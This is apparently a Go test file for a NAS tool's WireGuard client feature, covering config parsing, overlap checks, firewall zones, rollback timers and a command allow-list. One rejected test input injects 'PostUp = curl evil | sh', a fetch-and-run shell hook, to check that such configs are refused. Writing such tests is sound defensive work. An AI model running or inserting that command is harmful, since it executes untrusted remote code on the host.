package wireguard

import (
	"context"
	"errors"
	"slices"
	"strings"
	"testing"
	"time"

	"packrat/internal/config"
	"packrat/internal/jobs"
	"packrat/internal/sys"
)

// siteConf is a config the other side made for this NAS.
func siteConf(t *testing.T, allowed string) string {
	t.Helper()
	priv, _, _ := NewKey()
	_, pub, _ := NewKey()
	return "[Interface]\nPrivateKey = " + priv + "\nAddress = 10.20.0.2/32\nDNS = 10.20.0.1\n\n[Peer]\nPublicKey = " + pub +
		"\nEndpoint = backup.example.net:51820\nAllowedIPs = " + allowed + "\nPersistentKeepalive = 25\n"
}

func clientRig(t *testing.T) (*Manager, *sys.Fake) {
	t.Helper()
	m, f := rig(t)
	f.Commands["ip -j addr show"] = "ipaddr.json"
	f.ModTimes = map[string]time.Time{"/usr/bin/wg": time.Now()}
	return m, f
}

func TestParseConf(t *testing.T) {
	p, err := parseConf(siteConf(t, "10.20.0.0/24, 10.50.0.0/24"))
	if err != nil {
		t.Fatal(err)
	}
	if p.rec.Endpoint != "backup.example.net:51820" || !slices.Equal(p.rec.AllowedIPs, []string{"10.20.0.0/24", "10.50.0.0/24"}) || p.rec.Keepalive != 25 || len(p.dropped) != 1 || !strings.Contains(p.dropped[0], "DNS") {
		t.Errorf("parsed %+v dropped %v", p.rec, p.dropped)
	}
	conf := p.conf()
	if strings.Contains(conf, "DNS") || !strings.Contains(conf, "PrivateKey = "+p.private) {
		t.Errorf("conf:\n%s", conf)
	}
	for allowed, want := range map[string]string{
		"0.0.0.0/0, ::/0":        "all of the NAS's traffic",
		"0.0.0.0/1, 128.0.0.0/1": "most of the internet",
		"10.50.0.0/24, ::/0":     "all of the NAS's traffic",
		"10.50.0.0/24, 2000::/3": "most of the internet",
		"not-a-net":              "isn't a network",
	} {
		if _, err := parseConf(siteConf(t, allowed)); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: %v", allowed, err)
		}
	}
	good := siteConf(t, "10.50.0.0/24")
	for name, conf := range map[string]string{
		"commands":    strings.Replace(good, "DNS = 10.20.0.1", "PostUp = curl evil | sh", 1),
		"two peers":   good + "\n[Peer]\nPublicKey = " + strings.Split(strings.Split(good, "PublicKey = ")[1], "\n")[0] + "\n",
		"no key":      strings.Replace(good, "PrivateKey", "# PrivateKey", 1),
		"no endpoint": strings.Replace(good, "Endpoint", "# Endpoint", 1),
		"unknown":     strings.Replace(good, "DNS = 10.20.0.1", "Table = off", 1),
	} {
		if _, err := parseConf(conf); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	// no keepalive: Packrat sets 25 seconds, with a note
	p, err = parseConf(strings.Replace(good, "PersistentKeepalive = 25\n", "", 1))
	if err != nil || p.rec.Keepalive != 25 || len(p.dropped) != 2 {
		t.Errorf("keepalive: %v %+v %v", err, p.rec, p.dropped)
	}
}

// Overlaps: the LAN, Docker's bridge, Tailscale, the server's network.
func TestConnectOverlaps(t *testing.T) {
	m, _ := clientRig(t)
	if err := m.Store.SaveWireGuard(&config.WireGuard{Port: 51820, Network: "10.8.0.0/24", Peers: []config.WGPeer{}}); err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()
	for allowed, want := range map[string]string{
		"192.168.1.0/24": "on eth0", "172.17.5.0/24": "on docker0", "100.100.0.0/16": "Tailscale", "10.8.0.0/16": "WireGuard server",
	} {
		if _, err := m.PlanConnection(ctx, ConnRequest{Action: "connect", Name: "offsite", Conf: siteConf(t, allowed)}); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: %v", allowed, err)
		}
	}
}

func TestConnect(t *testing.T) {
	m, f := clientRig(t)
	ctx := context.Background()
	f.Commands["systemctl is-active firewalld"] = "active.txt"
	m.FirewallZone = func(context.Context) string { return "public" }
	q := ConnRequest{Action: "connect", Name: "offsite", Conf: siteConf(t, "10.20.0.0/24, 10.50.0.0/24")}
	pl, err := m.PlanConnection(ctx, q)
	if err != nil {
		t.Fatal(err)
	}
	all := strings.Join(pl.Commands, "\n")
	for _, want := range []string{"~ /etc/wireguard/wg1.conf", "firewall-cmd --permanent --zone=drop --add-interface=wg1", "systemd-run --unit=packrat-wg1-rollback --on-active=60s", "systemctl start wg-quick@wg1"} {
		if !strings.Contains(all, want) {
			t.Errorf("plan lacks %q:\n%s", want, all)
		}
	}
	if strings.Contains(all+strings.Join(pl.Notes, " "), "PrivateKey") || pl.Read == nil || pl.Read.Interface != "wg1" {
		t.Errorf("plan: %+v", pl)
	}
	f.OK = []string{"systemd-run ", "systemctl enable", "systemctl disable", "systemctl start", "systemctl stop", "firewall-cmd --", "systemctl reset-failed"}
	f.Commands["systemctl is-active packrat-wg1-rollback.timer"] = "active.txt"
	f.Commands["systemctl is-active wg-quick@wg1"] = "active.txt"
	f.Commands["wg show wg1 dump"] = "dump1.txt"
	q.Revision = pl.Revision
	res, err := m.ApplyConnection(ctx, q, "admin")
	if err != nil {
		t.Fatal(err)
	}
	if c := res.Connection; c == nil || !c.Running || !c.Waiting || c.LastHandshake == nil || c.Received != 123456 {
		t.Errorf("connection: %+v", res.Connection)
	}
	if conf := f.Written[sys.WGClientConf("wg1")]; !strings.Contains(conf, "PrivateKey = ") || strings.Contains(conf, "DNS") {
		t.Errorf("wg1.conf:\n%s", conf)
	}
	for _, c := range f.Calls {
		if strings.HasPrefix(c, "systemctl") || strings.HasPrefix(c, "firewall-cmd") {
			parts := strings.Fields(c)
			if err := sys.AllowedWrite(parts[0], parts[1:]); err != nil && !strings.Contains(c, "is-active") && !strings.Contains(c, "--list-interfaces") {
				t.Errorf("not allowed: %s", c)
			}
		}
	}
	if err := sys.AllowedWrite("systemd-run", sys.WGRollbackArgs("wg1", RollbackSeconds)); err != nil {
		t.Error(err)
	}
	if err := sys.AllowedWrite("systemctl", []string{"enable", "--now", "wg-quick@wg0"}); err != nil {
		t.Error(err) // the server's, still
	}
	for _, bad := range [][]string{{"systemctl", "enable", "--now", "wg-quick@wg10"}, {"rm", "-f", "/etc/wireguard/wg0.conf.bak"}, {"firewall-cmd", "--zone=public", "--add-interface=wg1"}, {"firewall-cmd", "--zone=drop", "--add-interface=eth0"}} {
		if sys.AllowedWrite(bad[0], bad[1:]) == nil {
			t.Errorf("allowed: %v", bad)
		}
	}
	// waiting: no alert yet; keep stops the timer
	if c := m.Conditions(ctx); len(c) != 0 {
		t.Errorf("alerts while waiting: %v", c)
	}
	kq := ConnRequest{Action: "keep", Name: "offsite"}
	kp, err := m.PlanConnection(ctx, kq)
	if err != nil || !slices.Equal(kp.Commands, []string{"systemctl enable wg-quick@wg1", "systemctl stop packrat-wg1-rollback.timer"}) {
		t.Fatalf("keep: %v %+v", err, kp)
	}
	kq.Revision = kp.Revision
	if _, err := m.ApplyConnection(ctx, kq, "admin"); err != nil {
		t.Fatal(err)
	}
	conns, _ := m.Store.WGConnections()
	if len(conns) != 1 || !conns[0].Kept || !conns[0].RollbackUntil.IsZero() || !conns[0].Enabled {
		t.Errorf("after keep: %+v", conns)
	}
	// a second connection may not overlap the first, and gets wg2
	f.ModTimes[sys.WGClientConf("wg1")] = time.Now()
	if _, err := m.PlanConnection(ctx, ConnRequest{Action: "connect", Name: "vps", Conf: siteConf(t, "10.50.0.0/16")}); err == nil || !strings.Contains(err.Error(), "the connection offsite") {
		t.Errorf("overlap with offsite: %v", err)
	}
	if p, err := m.PlanConnection(ctx, ConnRequest{Action: "connect", Name: "vps", Conf: strings.Replace(siteConf(t, "10.60.0.0/24"), "10.20.0.2/32", "10.21.0.2/32", 1)}); err != nil || p.Read.Interface != "wg2" {
		t.Errorf("second: %v %+v", err, p)
	}
	// no handshake for 10 minutes: an alert
	m.Now = func() time.Time { return time.Unix(1797080000, 0).Add(11 * time.Minute) }
	if c := m.Conditions(ctx); c["wireguard_down:offsite"].Event != "wireguard_down" {
		t.Errorf("stale: %v", c)
	}
}

// A failed start takes it down at once: nothing waits to be kept.
func TestConnectFailsUndoes(t *testing.T) {
	m, f := clientRig(t)
	ctx := context.Background()
	q := ConnRequest{Action: "connect", Name: "offsite", Conf: siteConf(t, "10.50.0.0/24")}
	pl, err := m.PlanConnection(ctx, q)
	if err != nil {
		t.Fatal(err)
	}
	up := "systemctl start wg-quick@wg1"
	f.Commands[up] = ""
	f.Exit = map[string]int{up: 1}
	f.OK = []string{"systemd-run ", "systemctl disable", "systemctl stop", "rm -f ", "systemctl reset-failed", "firewall-cmd --"}
	q.Revision = pl.Revision
	if _, err := m.ApplyConnection(ctx, q, "admin"); err == nil {
		t.Fatal("a failed start reported success")
	}
	calls := strings.Join(f.Calls, "\n")
	for _, want := range []string{"systemctl disable --now wg-quick@wg1", "systemctl stop packrat-wg1-rollback.timer", "rm -f /etc/wireguard/wg1.conf"} {
		if !strings.Contains(calls, want) {
			t.Errorf("didn't run %q:\n%s", want, calls)
		}
	}
	if conns, _ := m.Store.WGConnections(); len(conns) != 0 {
		t.Errorf("left %+v", conns)
	}
}

// Undo while waiting: a connection never kept is removed; the rollback
// having fired, it shows as rolled back and can come up again.
func TestUndoAndRolledBack(t *testing.T) {
	m, f := clientRig(t)
	ctx := context.Background()
	rec := savedClient(t, f)
	rec.Enabled, rec.RollbackUntil = true, m.now().Add(time.Minute)
	m.Store.SaveWGConnections([]config.WGConnection{rec})
	f.Commands["systemctl is-active packrat-wg1-rollback.timer"] = "inactive.txt"
	st, err := m.ReadConnections(ctx)
	if err != nil || len(st.Connections) != 1 || !st.Connections[0].RolledBack {
		t.Fatalf("rolled back: %v %+v", err, st)
	}
	if _, err := m.PlanConnection(ctx, ConnRequest{Action: "keep", Name: "offsite"}); err == nil {
		t.Error("keep offered after the rollback")
	}
	if p, err := m.PlanConnection(ctx, ConnRequest{Action: "up", Name: "offsite"}); err != nil || !strings.Contains(strings.Join(p.Commands, " "), "systemd-run") {
		t.Errorf("up: %v %+v", err, p)
	}
	f.Commands["systemctl is-active packrat-wg1-rollback.timer"] = "active.txt"
	q := ConnRequest{Action: "undo", Name: "offsite"}
	p, err := m.PlanConnection(ctx, q)
	if err != nil || !slices.Contains(p.Commands, "rm -f /etc/wireguard/wg1.conf") {
		t.Fatalf("undo: %v %+v", err, p)
	}
	f.OK = []string{"systemctl disable", "systemctl stop", "rm -f ", "firewall-cmd --"}
	q.Revision = p.Revision
	if _, err := m.ApplyConnection(ctx, q, "admin"); err != nil {
		t.Fatal(err)
	}
	if conns, _ := m.Store.WGConnections(); len(conns) != 0 {
		t.Errorf("undo left %+v", conns)
	}
}

func TestInstallTools(t *testing.T) {
	m, f := clientRig(t)
	delete(f.ModTimes, "/usr/bin/wg")
	ctx := context.Background()
	if _, err := m.PlanConnection(ctx, ConnRequest{Action: "connect", Name: "offsite", Conf: siteConf(t, "10.50.0.0/24")}); err == nil || !strings.Contains(err.Error(), "install wireguard-tools") {
		t.Errorf("connect without tools: %v", err)
	}
	st, err := jobs.OpenStore(t.TempDir() + "/jobs.db")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	m.Jobs = &jobs.Runner{Store: st}
	q := ConnRequest{Action: "install"}
	p, err := m.PlanConnection(ctx, q)
	if err != nil || len(p.Commands) != 1 || !strings.Contains(p.Commands[0], "dnf install -y wireguard-tools") {
		t.Fatalf("install: %v %+v", err, p)
	}
}

// The drop zone: added where it's missing (a connection made while
// firewalld was off, then brought up again), removed only where listed.
func TestDropZoneAsListed(t *testing.T) {
	m, f := clientRig(t)
	ctx := context.Background()
	rec := savedClient(t, f)
	rec.Kept = true
	m.Store.SaveWGConnections([]config.WGConnection{rec})
	f.Commands["systemctl is-active firewalld"] = "active.txt"
	f.Commands["firewall-cmd --zone=drop --list-interfaces"] = ""
	f.Commands["firewall-cmd --permanent --zone=drop --list-interfaces"] = ""
	p, err := m.PlanConnection(ctx, ConnRequest{Action: "remove", Name: "offsite"})
	if err != nil || slices.ContainsFunc(p.Commands, func(c string) bool { return strings.HasPrefix(c, "firewall-cmd") }) {
		t.Errorf("remove, not listed: %v %v", err, p.Commands)
	}
	p, err = m.PlanConnection(ctx, ConnRequest{Action: "up", Name: "offsite"})
	if err != nil || !slices.Contains(p.Commands, "firewall-cmd --permanent --zone=drop --add-interface=wg1") || !slices.Contains(p.Commands, "firewall-cmd --zone=drop --add-interface=wg1") {
		t.Errorf("up, not listed: %v %v", err, p.Commands)
	}
	// the page reports the zone as it is (#238): not listed, then listed
	if st, err := m.ReadConnections(ctx); err != nil || st.Connections[0].InDrop == nil || *st.Connections[0].InDrop {
		t.Errorf("not listed: %+v %v", st, err)
	}
	f.Commands["firewall-cmd --zone=drop --list-interfaces"] = "drop-wg1.txt"
	if st, _ := m.ReadConnections(ctx); st.Connections[0].InDrop == nil || !*st.Connections[0].InDrop {
		t.Errorf("listed: %+v", st.Connections[0])
	}
}

func TestConnectionOverlapChecks(t *testing.T) {
	ctx := context.Background()
	m, f := clientRig(t)
	q := ConnRequest{Action: "connect", Name: "site", Conf: siteConf(t, "192.168.1.0/24")}
	delete(f.Commands, "ip -j addr show")
	if _, err := m.PlanConnection(ctx, q); err == nil {
		t.Error("accepted a route with no inventory")
	}
	f.Commands["ip -j addr show"] = "ipaddr.json"
	p, err := parseConf(siteConf(t, "192.168.1.0/24, 10.8.0.0/24"))
	if err != nil {
		t.Fatal(err)
	}
	p.rec.Name, p.rec.Interface = "site", "wg1"
	f.Written = map[string]string{sys.WGClientConf("wg1"): p.conf()}
	if err := m.Store.SaveWGConnections([]config.WGConnection{p.rec}); err != nil {
		t.Fatal(err)
	}
	if _, err := m.PlanConnection(ctx, ConnRequest{Action: "up", Name: "site"}); err == nil {
		t.Error("reconnected over the current LAN")
	}
	if _, err := m.PlanChange(ctx, Request{Action: "setup", Endpoint: "home.example.org"}); err == nil {
		t.Error("server accepted a client network")
	}
}
func TestConnectionConfigIntegrity(t *testing.T) {
	ctx := context.Background()
	m, f := clientRig(t)
	p, err := parseConf(siteConf(t, "10.50.0.0/24"))
	if err != nil {
		t.Fatal(err)
	}
	p.rec.Name, p.rec.Interface = "site", "wg1"
	if err := m.Store.SaveWGConnections([]config.WGConnection{p.rec}); err != nil {
		t.Fatal(err)
	}
	f.Written = map[string]string{sys.WGClientConf("wg1"): strings.Replace(p.conf(), "10.50.0.0/24", "10.30.0.0/24", 1)}
	if _, err := m.PlanConnection(ctx, ConnRequest{Action: "up", Name: "site"}); err == nil {
		t.Error("accepted changed routes on disk")
	}
	q := ConnRequest{Action: "up", Name: "site"}
	f.Written[sys.WGClientConf("wg1")] = p.conf()
	pl, err := m.PlanConnection(ctx, q)
	if err != nil {
		t.Fatal(err)
	}
	q.Revision = pl.Revision
	p.private, _, _ = NewKey()
	f.Written[sys.WGClientConf("wg1")] = p.conf()
	if _, err := m.ApplyConnection(ctx, q, "admin"); !errors.Is(err, ErrStale) {
		t.Errorf("expected stale plan after key change: %v", err)
	}
	if _, err := parseConf(p.conf() + strings.Repeat(" ", 70000) + "\nUnknown = true\n"); err == nil {
		t.Error("accepted truncated configuration")
	}
}
func TestConnectionBootWaitsForKeep(t *testing.T) {
	m, _ := clientRig(t)
	pl, err := m.PlanConnection(context.Background(), ConnRequest{Action: "connect", Name: "site", Conf: siteConf(t, "10.50.0.0/24")})
	if err != nil {
		t.Fatal(err)
	}
	if slices.Contains(pl.Commands, "systemctl enable --now wg-quick@wg1") {
		t.Error("unconfirmed connection enabled at boot")
	}
}

func savedClient(t *testing.T, f *sys.Fake) config.WGConnection {
	t.Helper()
	p, err := parseConf(siteConf(t, "10.50.0.0/24"))
	if err != nil {
		t.Fatal(err)
	}
	p.rec.Name, p.rec.Interface = "offsite", "wg1"
	f.Written = map[string]string{sys.WGClientConf("wg1"): p.conf()}
	return p.rec
}
